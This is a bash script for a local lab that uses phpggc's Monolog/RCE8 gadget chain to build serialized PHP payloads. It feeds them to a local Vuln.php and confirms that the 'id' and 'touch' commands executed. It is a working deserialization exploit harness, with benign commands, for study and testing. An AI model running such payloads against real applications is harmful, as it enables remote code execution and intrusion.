#!/usr/bin/env bash
# Local PHP deserialization lab with phpggc and Monolog 3.1.0.
# Local files only. The test command prints id and touches a marker.
set -euo pipefail
cd "$(dirname "$0")"

PHPGGC="${PHPGGC:-./phpggc/phpggc}"
if [ ! -f "$PHPGGC" ]; then
  echo "[!] phpggc not found at $PHPGGC"
  echo "    git clone https://github.com/ambionics/phpggc"
  echo "    PHPGGC=/path/to/phpggc/phpggc bash run.sh"
  exit 2
fi

if ! command -v php >/dev/null; then
  echo "[!] php-cli is required: apt-get install -y php-cli php-mbstring php-xml"
  exit 2
fi

if [ ! -d vendor ]; then
  echo "[*] installing Monolog 3.1.0"
  COMPOSER_ALLOW_SUPERUSER=1 composer install --no-interaction --quiet
fi

rm -f payload.bin marker.txt
echo "[*] generating Monolog/RCE8 payload"
php "$PHPGGC" Monolog/RCE8 system 'id' > payload.bin 2>/dev/null
printf '    %s bytes, prefix ' "$(wc -c < payload.bin | tr -d ' ')"
od -An -c -N10 payload.bin | tr -d ' \n'
printf '\n'

echo "[*] deserializing (id output expected)"
OUT="$(php Vuln.php payload.bin)"
printf '%s\n' "$OUT"
if printf '%s' "$OUT" | grep -q 'uid='; then
  echo "[ok] command executed"
else
  echo "[fail] no command output"
  exit 1
fi

echo "[*] generating marker payload"
php "$PHPGGC" Monolog/RCE8 system 'touch marker.txt' > payload2.bin 2>/dev/null
php Vuln.php payload2.bin >/dev/null
sleep 1
if [ -f marker.txt ]; then
  echo "[ok] marker created"
else
  echo "[fail] marker not created"
  exit 1
fi
